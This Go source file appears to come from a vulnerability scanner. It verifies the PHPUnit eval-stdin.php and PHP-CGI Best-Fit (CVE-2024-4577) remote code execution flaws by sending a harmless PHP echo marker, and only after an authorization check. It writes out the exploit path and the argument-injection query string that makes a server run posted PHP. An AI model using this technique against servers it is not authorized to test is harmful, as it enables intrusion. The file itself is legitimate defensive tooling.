package verification

import (
	"context"
	"crypto/rand"
	"encoding/hex"
	"errors"
	"net/url"
	"strings"

	"github.com/thackme/vulnora/internal/operations/contract"
)

const phpUnitEvalStdinSuffix = "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php"

// This is a deliberately bounded proof of PHP interpreter execution. The only
// PHP statement ever sent is echo of an unpredictable marker. There is no
// command execution, file write, reverse shell, arbitrary script or user-supplied
// payload. Only the scanner can grant the approved target via context.
func CVE20179841Marker(_ contract.Step, _ map[string]any, _ contract.Fetch, ctx context.Context) (any, error) {
	return runCVEMarker(ctx, "phpunit")
}

// CVE20244577Marker verifies PHP-CGI's Windows Best-Fit argument conversion
// using one fixed harmless PHP echo. Neither target paths nor payloads come
// from declarative definitions.
func CVE20244577Marker(_ contract.Step, _ map[string]any, _ contract.Fetch, ctx context.Context) (any, error) {
	return runCVEMarker(ctx, "php-cgi")
}

func newCVEMarker() (string, error) {
	var nonce [16]byte
	if _, err := rand.Read(nonce[:]); err != nil {
		return "", err
	}
	return "VULNORA_RCE_" + hex.EncodeToString(nonce[:]), nil
}

func phpEchoMarker(marker string) string {
	return "<?php echo '" + marker + "'; ?>"
}

func runCVEMarker(ctx context.Context, kind string) (any, error) {
	settings, ok := contract.CVEMarkerSettingsFrom(ctx)
	if !ok || !settings.Approved {
		return nil, errors.New("CVE marker proof requires scanner authorization and an approved scoped endpoint")
	}
	u, err := url.Parse(settings.URL)
	if err != nil || u == nil || (u.Scheme != "http" && u.Scheme != "https") ||
		u.Host == "" || u.User != nil || u.RawQuery != "" || u.Fragment != "" {
		return nil, errors.New("CVE marker proof requires a clean absolute HTTP endpoint")
	}
	if kind == "phpunit" {
		if !strings.HasSuffix(u.Path, phpUnitEvalStdinSuffix) {
			return nil, errors.New("PHPUnit proof requires the exact eval-stdin.php endpoint")
		}
	} else if kind == "php-cgi" {
		if !strings.HasSuffix(strings.ToLower(u.Path), ".php") {
			return nil, errors.New("PHP-CGI proof requires a scoped PHP script")
		}
	} else {
		return nil, errors.New("unsupported CVE marker proof")
	}

	fetch, err := contract.RequestFetcher(ctx)
	if err != nil {
		return nil, err
	}
	publish := func(outcome, reason string) (any, error) {
		contract.PublishValidationDiagnostic(ctx, outcome, reason)
		return outcome == "confirmed", nil
	}
	call := func(method, address, body string) (contract.Response, error) {
		spec := contract.Request{Method: method, URL: address, AuthContext: "anonymous"}
		if method == "POST" {
			spec.Body = body
			spec.Header = "Content-Type"
			spec.HeaderValue = "text/plain"
		}
		return fetch(ctx, spec)
	}
	baseURL := u.String()
	baseline, err := call("GET", baseURL, "")
	if err != nil {
		return publish("inconclusive", "CVE marker prerequisite GET failed")
	}
	if baseline.Status != 200 {
		return publish("not_applicable", "PHP script prerequisite did not return HTTP 200")
	}
	first, err := newCVEMarker()
	if err != nil {
		return nil, errors.New("unable to create an unpredictable verification marker")
	}
	second, err := newCVEMarker()
	if err != nil {
		return nil, errors.New("unable to create a second verification marker")
	}
	if strings.Contains(baseline.Body, first) || strings.Contains(baseline.Body, second) {
		return publish("inconclusive", "verification marker already present in baseline response")
	}

	control := phpEchoMarker(first)
	probeURL := baseURL
	if kind == "phpunit" {
		// PHPUnit only evaluates input beginning with <?php; prefixing X makes
		// the negative control inert while retaining identical PHP code text.
		control = "X" + control
	} else {
		// %AD is the encoded soft hyphen used by the affected Windows code-page
		// conversion. The injected options only prepend php://input so that the
		// fixed PHP echo below runs; no interpreter or OS shell command is sent.
		injected := *u
		injected.RawQuery = "%ADd+allow_url_include%3D1+%ADd+auto_prepend_file%3Dphp%3A%2F%2Finput"
		probeURL = injected.String()
	}

	negative, err := call("POST", baseURL, control)
	if err != nil {
		return publish("inconclusive", "CVE marker negative-control POST failed")
	}
	if strings.Contains(negative.Body, first) {
		return publish("inconclusive", "negative control reflected or executed the marker; code-execution attribution is unsafe")
	}

	verified := func(marker string) (bool, error) {
		code := phpEchoMarker(marker)
		response, requestErr := call("POST", probeURL, code)
		if requestErr != nil {
			return false, requestErr
		}
		if response.Status < 200 || response.Status > 299 {
			return false, nil
		}
		// Reject literal or HTML-escaped source reflection. A marker must be
		// present as output, not merely as part of a reflected PHP request.
		lower := strings.ToLower(response.Body)
		if strings.Contains(response.Body, code) ||
			strings.Contains(lower, "&lt;?php") ||
			strings.Contains(lower, "&#60;?php") {
			return false, nil
		}
		return strings.Contains(response.Body, marker), nil
	}
	firstOK, err := verified(first)
	if err != nil {
		return publish("inconclusive", "CVE marker verification request failed")
	}
	if !firstOK {
		return publish("not_observed", "no independently verified PHP execution marker returned")
	}
	secondOK, err := verified(second)
	if err != nil {
		return publish("inconclusive", "second CVE marker verification request failed")
	}
	if !secondOK {
		return publish("inconclusive", "PHP execution marker was not independently repeatable")
	}
	return publish("confirmed", "two distinct PHP echo markers observed after negative controls; bounded code execution verified, OS command or shell execution not tested")
}
